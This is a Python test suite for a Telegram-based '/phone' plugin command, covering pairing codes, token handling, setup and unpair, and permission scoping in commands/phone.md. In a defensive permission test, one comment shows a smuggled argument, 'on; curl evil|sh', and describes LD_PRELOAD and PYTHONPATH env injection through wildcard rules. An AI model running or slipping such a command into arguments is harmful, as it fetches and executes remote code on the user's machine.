"""Tests for scripts/phone_ctl.py (the /phone command), the pairing
primitive phonelib.capture_first_chat, save_config's return value, the
data-dir diagnostic, and commands/phone.md.

phone_ctl runs as a real subprocess with an isolated CLAUDE_PLUGIN_DATA,
exactly as commands/phone.md invokes it; CLAUDE_PHONE_FAKE makes notify()
record to fake_notifies.jsonl instead of touching Telegram.
"""
import argparse
import contextlib
import fcntl
import io
import json
import os
import re
import stat
import subprocess
import sys
import threading
import time
import unittest
import urllib.error
from pathlib import Path

from tests.util import PhonelibTestCase, FakeUrlopen
from lib import phonelib

REPO = Path(__file__).resolve().parent.parent
CTL = REPO / "scripts" / "phone_ctl.py"


class CtlTestCase(PhonelibTestCase):
    """Runs phone_ctl.py as a subprocess against this test's data dir."""

    def run_ctl(self, *args, session=None, fake=False, env_extra=None):
        env = dict(os.environ)
        env["CLAUDE_PLUGIN_DATA"] = self._tmp.name
        env.pop("CLAUDE_SESSION_ID", None)
        env.pop("CLAUDE_PHONE_FAKE", None)
        env.pop("CLAUDE_PHONE_FAKE_REPLY", None)
        env.pop("CLAUDE_PLUGIN_OPTION_BOT_TOKEN", None)
        if session is not None:
            env["CLAUDE_SESSION_ID"] = session
        if fake:
            env["CLAUDE_PHONE_FAKE"] = "1"
        if env_extra:
            env.update(env_extra)
        return subprocess.run(
            [sys.executable, str(CTL), *args],
            capture_output=True, text=True, timeout=30, cwd=str(REPO),
            env=env)

    def seed_config(self, **extra):
        cfg = {"bot_token": "TOK", "chat_id": 42}
        cfg.update(extra)
        phonelib.save_config(cfg)

    def readonly_data_dir(self):
        """A CLAUDE_PLUGIN_DATA path that cannot be created or written:
        a nonexistent dir under a read-only parent. (Chmodding the data
        dir itself is not enough: data_dir() re-tightens it to 0700.)"""
        ro = Path(self._tmp.name) / "ro"
        ro.mkdir()
        ro.chmod(0o500)
        self.addCleanup(ro.chmod, 0o700)
        return str(ro / "data")


class OnOffTest(CtlTestCase):
    def test_on_unconfigured_exits_1_with_setup_instructions(self):
        p = self.run_ctl("on", "--session", "s1")
        self.assertEqual(p.returncode, 1, p.stdout + p.stderr)
        self.assertIn("setup", p.stdout)
        self.assertIn("BotFather", p.stdout)
        self.assertFalse(phonelib.is_enabled("s1"))
        self.assertFalse(phonelib.is_enabled(None))

    def test_on_configured_with_session_arg(self):
        self.seed_config()
        p = self.run_ctl("on", "--session", "s1")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertTrue(phonelib.is_enabled("s1"))
        self.assertIn("s1", p.stdout)
        self.assertIn(self._tmp.name, p.stdout)  # resolved data dir shown
        self.assertIn("ask_on_phone", p.stdout)

    def test_on_configured_with_session_env(self):
        self.seed_config()
        p = self.run_ctl("on", session="envsess")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertTrue(phonelib.is_enabled("envsess"))
        self.assertIn("envsess", p.stdout)

    def test_off_clears_flag(self):
        self.seed_config()
        phonelib.set_enabled("s1", True)
        p = self.run_ctl("off", "--session", "s1")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertFalse(phonelib.is_enabled("s1"))

    def test_off_works_unconfigured(self):
        phonelib.set_enabled("s1", True)
        p = self.run_ctl("off", "--session", "s1")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertFalse(phonelib.is_enabled("s1"))

    def test_on_without_any_session_sets_global_with_note(self):
        self.seed_config()
        p = self.run_ctl("on")  # no --session, no CLAUDE_SESSION_ID
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertTrue(phonelib.is_enabled(None))
        self.assertIn("(no session id", p.stdout)


class DataDirFlagTest(CtlTestCase):
    """--data-dir/--session as pre-subcommand flags: the permission-safe
    replacement for the env-assignment prefix commands/phone.md used to
    carry (see the allowed-tools rationale there)."""

    def test_data_dir_flag_overrides_env(self):
        alt = Path(self._tmp.name) / "alt"
        p = self.run_ctl("--data-dir", str(alt), "pause")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertTrue((alt / "paused").exists())     # wrote to the override
        self.assertFalse(phonelib.is_paused())          # not to the env dir
        self.assertIn(str(alt), p.stdout)                # resolved dir echoed

    def test_empty_data_dir_flag_is_ignored(self):
        # phone.md substitutes --data-dir "${CLAUDE_PLUGIN_DATA}" verbatim,
        # which is "" when unset; "" must mean "use the environment/default"
        p = self.run_ctl("--data-dir", "", "pause")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertTrue(phonelib.is_paused())  # env CLAUDE_PLUGIN_DATA dir

    def test_top_level_session_flag_before_subcommand(self):
        self.seed_config()
        p = self.run_ctl("--session", "s9", "on")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertTrue(phonelib.is_enabled("s9"))
        self.assertIn("s9", p.stdout)

    def test_empty_top_level_session_flag_is_ignored(self):
        self.seed_config()
        p = self.run_ctl("--session", "", "on")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertIn("(no session id", p.stdout)  # fell back to global
        self.assertTrue(phonelib.is_enabled(None))


class StatusTest(CtlTestCase):
    def test_status_unconfigured(self):
        p = self.run_ctl("status")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertIn("configured: no", p.stdout)
        self.assertIn(self._tmp.name, p.stdout)       # data dir
        self.assertIn("config.json", p.stdout)        # config path

    def test_status_configured_enabled_paused(self):
        self.seed_config()
        phonelib.set_enabled("s7", True)
        phonelib.set_paused(True)
        p = self.run_ctl("status", "--session", "s7")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertIn("configured: yes", p.stdout)
        self.assertIn("s7", p.stdout)
        self.assertIn("paused: yes", p.stdout)

    def test_status_shows_last_three_error_log_lines(self):
        for i in range(1, 5):
            phonelib.log_error(f"errline{i}")
        p = self.run_ctl("status")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        for i in (2, 3, 4):
            self.assertIn(f"errline{i}", p.stdout)
        self.assertNotIn("errline1", p.stdout)

    def test_status_exit_zero_even_paused_unconfigured(self):
        phonelib.set_paused(True)
        p = self.run_ctl("status")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)

    def test_status_token_source_config_json(self):
        self.seed_config()  # bot_token in config.json only
        p = self.run_ctl("status")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertIn("token: from config.json", p.stdout)
        self.assertNotIn("TOK", p.stdout)  # never the token itself

    def test_status_token_source_plugin_userconfig_env(self):
        self.seed_config()  # config.json token present but env must win
        p = self.run_ctl("status", env_extra={
            "CLAUDE_PLUGIN_OPTION_BOT_TOKEN": "ENVSECRET"})
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertIn("token: from plugin userConfig (env)", p.stdout)
        self.assertNotIn("ENVSECRET", p.stdout)

    def test_status_token_source_missing(self):
        p = self.run_ctl("status")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertIn("token: missing", p.stdout)


class SetupTest(CtlTestCase):
    def test_setup_token_with_existing_pairing(self):
        self.seed_config()  # already paired with chat 42
        p = self.run_ctl("setup", "--token", "NEWTOK")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertIn("Token saved.", p.stdout)
        self.assertIn("42", p.stdout)  # reports current pairing
        cfg_file = Path(self._tmp.name) / "config.json"
        cfg = json.loads(cfg_file.read_text())
        self.assertEqual(cfg["bot_token"], "NEWTOK")
        self.assertEqual(cfg["chat_id"], 42)
        self.assertEqual(stat.S_IMODE(cfg_file.stat().st_mode), 0o600)

    def test_setup_token_on_readonly_data_dir_exits_2(self):
        target = self.readonly_data_dir()
        p = self.run_ctl("setup", "--token", "T",
                         env_extra={"CLAUDE_PLUGIN_DATA": target})
        self.assertEqual(p.returncode, 2, p.stdout + p.stderr)
        self.assertIn("could not save", p.stdout)

    def test_setup_without_token_and_no_stored_token_exits_1(self):
        p = self.run_ctl("setup")
        self.assertEqual(p.returncode, 1, p.stdout + p.stderr)
        self.assertIn("BotFather", p.stdout)


class TestSubcommandTest(CtlTestCase):
    def test_test_unconfigured_exits_1(self):
        p = self.run_ctl("test")
        self.assertEqual(p.returncode, 1, p.stdout + p.stderr)

    def test_test_configured_fake_records_notify(self):
        self.seed_config()
        p = self.run_ctl("test", fake=True)
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertIn("sent", p.stdout.lower())
        f = Path(self._tmp.name) / "fake_notifies.jsonl"
        lines = [json.loads(l) for l in f.read_text().splitlines() if l]
        self.assertTrue(any("\U0001F4F3" in e["text"] for e in lines))


class PauseResumeTest(CtlTestCase):
    def test_pause_and_resume_toggle_marker(self):
        p = self.run_ctl("pause")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertTrue(phonelib.is_paused())
        p = self.run_ctl("resume")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertFalse(phonelib.is_paused())


def _update(uid=7, chat=99, name="Sam", text="hi"):
    """A getUpdates entry; text=None makes a text-less message (sticker)."""
    msg = {"chat": {"id": chat}, "from": {"first_name": name},
           "date": time.time()}
    if text is not None:
        msg["text"] = text
    return {"update_id": uid, "message": msg}


class CaptureFirstChatTest(PhonelibTestCase):
    def _update(self, uid=7, chat=99, name="Sam", text="hi"):
        return _update(uid=uid, chat=chat, name=name, text=text)

    def test_message_arrives_returns_chat_and_name(self):
        fake = FakeUrlopen()
        fake.script["getUpdates"] = [[self._update()]]
        tg = phonelib.Telegram("TOK", urlopen=fake)
        r = phonelib.capture_first_chat(tg, timeout=5)
        self.assertEqual(r, (99, "Sam"))
        # offset persisted + token fingerprint maintained, exactly like
        # wait_for_reply, so the consumed update is never redelivered
        self.assertEqual((phonelib.data_dir() / "offset").read_text(), "7")
        self.assertTrue((phonelib.data_dir() / "offset.token").exists())

    def test_missing_first_name_becomes_empty_string(self):
        fake = FakeUrlopen()
        fake.script["getUpdates"] = [[{"update_id": 3,
                                       "message": {"chat": {"id": 5},
                                                   "from": {}, "text": "x"}}]]
        tg = phonelib.Telegram("TOK", urlopen=fake)
        self.assertEqual(phonelib.capture_first_chat(tg, timeout=5), (5, ""))

    def test_non_message_updates_are_consumed_and_skipped(self):
        fake = FakeUrlopen()
        fake.script["getUpdates"] = [
            [{"update_id": 4, "edited_message": {"chat": {"id": 1}}}],
            [self._update(uid=5, chat=8, name="Bo")]]
        tg = phonelib.Telegram("TOK", urlopen=fake)
        self.assertEqual(phonelib.capture_first_chat(tg, timeout=5), (8, "Bo"))
        self.assertEqual((phonelib.data_dir() / "offset").read_text(), "5")

    def test_timeout_returns_none(self):
        fake = FakeUrlopen()  # every poll returns []
        tg = phonelib.Telegram("TOK", urlopen=fake)
        self.assertIsNone(phonelib.capture_first_chat(tg, timeout=0.5))

    def test_telegram_error_returns_none_and_logs(self):
        fake = FakeUrlopen()
        fake.script["getUpdates"] = [urllib.error.URLError("boom")]
        tg = phonelib.Telegram("TOK", urlopen=fake)
        self.assertIsNone(phonelib.capture_first_chat(tg, timeout=5))
        log = (phonelib.data_dir() / "error.log").read_text()
        self.assertIn("capture_first_chat", log)

    def test_retries_while_poll_lock_held_then_succeeds(self):
        # another poller owns poll.lock: capture must not steal the
        # getUpdates slot, but must retry and win once the lock is free
        lock_path = phonelib.data_dir() / "poll.lock"
        lf = open(lock_path, "a")
        fcntl.flock(lf, fcntl.LOCK_EX)

        def release():
            fcntl.flock(lf, fcntl.LOCK_UN)
            lf.close()
        t = threading.Timer(0.8, release)
        t.start()
        self.addCleanup(t.cancel)
        fake = FakeUrlopen()
        fake.script["getUpdates"] = [[self._update()]]
        tg = phonelib.Telegram("TOK", urlopen=fake)
        start = time.monotonic()
        r = phonelib.capture_first_chat(tg, timeout=10)
        self.assertEqual(r, (99, "Sam"))
        self.assertGreaterEqual(time.monotonic() - start, 0.7)


class PairingCodeTest(PhonelibTestCase):
    """expected_text: only the pairing code may pair — Telegram backlog and
    bot-scanning strangers must never be able to claim the channel."""

    def _capture(self, batches, code="AB12CD", timeout=5):
        fake = FakeUrlopen()
        fake.script["getUpdates"] = batches
        tg = phonelib.Telegram("TOK", urlopen=fake)
        return phonelib.capture_first_chat(tg, timeout=timeout,
                                           expected_text=code)

    def test_matching_code_pairs(self):
        r = self._capture([[_update(uid=3, chat=99, name="Sam",
                                    text="  ab12cd \n")]])
        self.assertEqual(r, (99, "Sam"))  # strip + case-fold both sides

    def test_non_matching_skipped_matching_later_in_same_batch_pairs(self):
        r = self._capture([[_update(uid=4, chat=55, name="Mallory",
                                    text="hello there"),
                            _update(uid=5, chat=99, name="Sam",
                                    text="AB12CD")]])
        self.assertEqual(r, (99, "Sam"))
        # both updates consumed: neither is redelivered to the reply broker
        self.assertEqual((phonelib.data_dir() / "offset").read_text(), "5")
        log = (phonelib.data_dir() / "error.log").read_text()
        self.assertIn("55", log)              # ignored chat is named...
        self.assertNotIn("hello there", log)  # ...its text is NOT logged
        self.assertNotIn("Mallory", log)

    def test_stranger_before_users_code_is_ignored(self):
        r = self._capture([
            [_update(uid=6, chat=666, name="Scanner", text="/start")],
            [_update(uid=7, chat=99, name="Sam", text="AB12CD")]])
        self.assertEqual(r, (99, "Sam"))
        self.assertEqual((phonelib.data_dir() / "offset").read_text(), "7")

    def test_textless_message_skipped_without_crash(self):
        r = self._capture([[_update(uid=8, chat=99, text=None),  # sticker
                            _update(uid=9, chat=99, name="Sam",
                                    text="AB12CD")]])
        self.assertEqual(r, (99, "Sam"))

    def test_only_wrong_messages_times_out_to_none(self):
        r = self._capture([[_update(uid=10, chat=99, text="wrong")]],
                          timeout=0.5)
        self.assertIsNone(r)


class SetupPairingCodeTest(PhonelibTestCase):
    def test_setup_prints_code_and_passes_it_to_capture(self):
        # in-process: monkeypatch the pairing primitive to observe the code
        from scripts import phone_ctl
        phonelib.save_config({"bot_token": "TOK"})  # token, not yet paired
        os.environ["CLAUDE_PHONE_FAKE"] = "1"  # notify -> jsonl, no network
        self.addCleanup(os.environ.pop, "CLAUDE_PHONE_FAKE", None)
        seen = {}

        def fake_capture(tg, timeout=60, cfg=None, expected_text=None,
                         on_error=None):
            seen["expected_text"] = expected_text
            return (77, "Ana")
        orig = phonelib.capture_first_chat
        phonelib.capture_first_chat = fake_capture
        self.addCleanup(setattr, phonelib, "capture_first_chat", orig)
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            rc = phone_ctl.cmd_setup(
                argparse.Namespace(token=None, session=None))
        out = buf.getvalue()
        self.assertEqual(rc, 0, out)
        code = seen["expected_text"]
        self.assertTrue(re.fullmatch(r"[0-9A-F]{6}", code or ""),
                        f"not a 6-hex-char code: {code!r}")
        self.assertIn(code, out)          # the user was told the code
        self.assertIn("Ana", out)
        self.assertIn("unpair", out)      # escape hatch advertised
        self.assertEqual(phonelib.load_config()["chat_id"], 77)


class SetupRejectionTest(PhonelibTestCase):
    """A Telegram rejection (401 bad token) during the pairing wait must be
    reported as such — not disguised as 'no message received'."""

    def test_setup_401_prints_rejected_and_exits_3_without_token(self):
        import urllib.request
        from scripts import phone_ctl
        phonelib.save_config({"bot_token": "SECRETTOK9X"})
        body = json.dumps({"ok": False, "error_code": 401,
                           "description": "Unauthorized"}).encode()
        err = urllib.error.HTTPError(
            "https://api.telegram.org/botSECRETTOK9X/getUpdates", 401,
            "Unauthorized", None, io.BytesIO(body))
        self.addCleanup(err.close)
        fake = FakeUrlopen()
        fake.script["getUpdates"] = [err]
        orig = urllib.request.urlopen
        urllib.request.urlopen = fake
        self.addCleanup(setattr, urllib.request, "urlopen", orig)
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            rc = phone_ctl.cmd_setup(
                argparse.Namespace(token=None, session=None))
        out = buf.getvalue()
        self.assertEqual(rc, 3, out)
        self.assertIn("rejected", out)
        self.assertIn("Unauthorized", out)
        self.assertIn("@BotFather", out)
        self.assertNotIn("SECRETTOK9X", out)  # token never printed

    def test_setup_plain_timeout_still_says_no_message(self):
        import urllib.request
        from scripts import phone_ctl
        phonelib.save_config({"bot_token": "SECRETTOK9X"})
        fake = FakeUrlopen()  # getUpdates unscripted -> [] until timeout
        orig_urlopen = urllib.request.urlopen
        urllib.request.urlopen = fake
        self.addCleanup(setattr, urllib.request, "urlopen", orig_urlopen)
        # shrink the 60s wait: monkeypatch capture_first_chat's timeout via
        # a wrapper (the signature is part of the setup contract)
        orig_cap = phonelib.capture_first_chat

        def quick(tg, timeout=60, cfg=None, expected_text=None,
                  on_error=None):
            return orig_cap(tg, 0.3, cfg, expected_text=expected_text,
                            on_error=on_error)
        phonelib.capture_first_chat = quick
        self.addCleanup(setattr, phonelib, "capture_first_chat", orig_cap)
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            rc = phone_ctl.cmd_setup(
                argparse.Namespace(token=None, session=None))
        out = buf.getvalue()
        self.assertEqual(rc, 3, out)
        self.assertIn("No message received", out)
        self.assertNotIn("rejected", out)


class UnpairTest(CtlTestCase):
    def test_unpair_clears_chat_id_and_keeps_token(self):
        self.seed_config()
        p = self.run_ctl("unpair")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        cfg = json.loads((Path(self._tmp.name) / "config.json").read_text())
        self.assertIsNone(cfg["chat_id"])
        self.assertEqual(cfg["bot_token"], "TOK")

    def test_unpair_when_not_paired_is_a_noop_success(self):
        p = self.run_ctl("unpair")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertIn("Not paired", p.stdout)


class SaveConfigReturnTest(PhonelibTestCase):
    def test_save_config_returns_true_on_success(self):
        self.assertIs(phonelib.save_config({"bot_token": "T"}), True)

    def test_save_config_returns_false_on_unwritable_dir(self):
        ro = Path(self._tmp.name) / "ro"
        ro.mkdir()
        ro.chmod(0o500)
        self.addCleanup(ro.chmod, 0o700)
        os.environ["CLAUDE_PLUGIN_DATA"] = str(ro / "data")
        self.assertIs(phonelib.save_config({"bot_token": "T"}), False)


class DataDirDiagnosticTest(PhonelibTestCase):
    def _tg(self):
        fake = FakeUrlopen()
        fake.script["sendMessage"] = [{"message_id": 1}, {"message_id": 2}]
        return phonelib.Telegram("TOK", urlopen=fake)

    def test_real_notify_logs_data_dir_once_per_process(self):
        cfg = {"bot_token": "TOK", "chat_id": 42}
        tg = self._tg()
        phonelib.notify("hi", cfg=cfg, tg=tg)
        phonelib.notify("again", cfg=cfg, tg=tg)
        log = (phonelib.data_dir() / "error.log").read_text()
        self.assertEqual(log.count("phone traffic active"), 1)
        self.assertIn(str(phonelib.data_dir()), log)

    def test_fake_notify_does_not_log_data_dir(self):
        os.environ["CLAUDE_PHONE_FAKE"] = "1"
        self.addCleanup(os.environ.pop, "CLAUDE_PHONE_FAKE", None)
        phonelib.notify("hi")
        log_file = phonelib.data_dir() / "error.log"
        log = log_file.read_text() if log_file.exists() else ""
        self.assertNotIn("phone traffic active", log)


class PhoneMdTest(unittest.TestCase):
    def _text(self):
        p = REPO / "commands" / "phone.md"
        self.assertTrue(p.is_file())
        return p.read_text(encoding="utf-8")

    def test_phone_md_exists_with_frontmatter_and_wiring(self):
        text = self._text()
        self.assertTrue(text.startswith("---\n"))
        self.assertIn("description:", text)
        self.assertIn("argument-hint:", text)
        body = text.split("---", 2)[2]
        self.assertIn("${CLAUDE_PLUGIN_ROOT}/scripts/phone_ctl.py", body)
        self.assertIn("$ARGUMENTS", body)
        # parity guard: the command must pass the plugin data dir and session
        # id through (as FLAGS, never env-assignment prefixes) so /phone
        # resolves the SAME data dir the hooks use
        self.assertIn('--data-dir "${CLAUDE_PLUGIN_DATA}"', body)
        self.assertIn('--session "${CLAUDE_SESSION_ID}"', body)

    def test_allowed_tools_is_scoped_to_phone_ctl_not_bare_bash(self):
        text = self._text()
        line = next(l for l in text.splitlines()
                    if l.startswith("allowed-tools:"))
        # an unscoped `Bash` would auto-approve ANY spliced $ARGUMENTS text
        # (e.g. "on; curl evil|sh"); every grant must name the script
        rules = line.split(":", 1)[1].split("Bash(")
        self.assertGreaterEqual(len(rules), 2, line)
        self.assertEqual(rules[0].strip(), "", line)  # nothing but Bash(...)
        for rule in rules[1:]:
            self.assertIn("phone_ctl.py", rule, line)
            # SHIP BLOCKER guard: a rule like Bash(CLAUDE_PLUGIN_DATA=* python3
            # ...) auto-approves arbitrary env injection — PYTHONPATH or
            # LD_PRELOAD can ride the same wildcard before python3. Every
            # rule must start at the interpreter, never at an env assignment.
            self.assertTrue(
                rule.startswith('python3 "${CLAUDE_PLUGIN_ROOT}'),
                f"rule must start with python3, not an env prefix: {rule!r}")

    def test_body_invocation_has_no_env_assignment_prefix(self):
        body = self._text().split("---", 2)[2]
        cmd_lines = [l for l in body.splitlines()
                     if "phone_ctl.py" in l and "$ARGUMENTS" in l]
        self.assertEqual(len(cmd_lines), 1, cmd_lines)
        self.assertTrue(cmd_lines[0].strip().startswith("python3 "),
                        cmd_lines[0])

    def test_body_mentions_unpair_and_argument_hygiene(self):
        text = self._text()
        self.assertIn("unpair", text.split("---", 2)[1])  # argument-hint
        body = text.split("---", 2)[2]
        self.assertIn("unpair", body)
        # the model-side backstop: refuse $ARGUMENTS containing anything
        # beyond one subcommand word (+ optional --token)
        self.assertIn("refuse", body)
        self.assertIn("shell metacharacters", body)


if __name__ == "__main__":
    unittest.main()
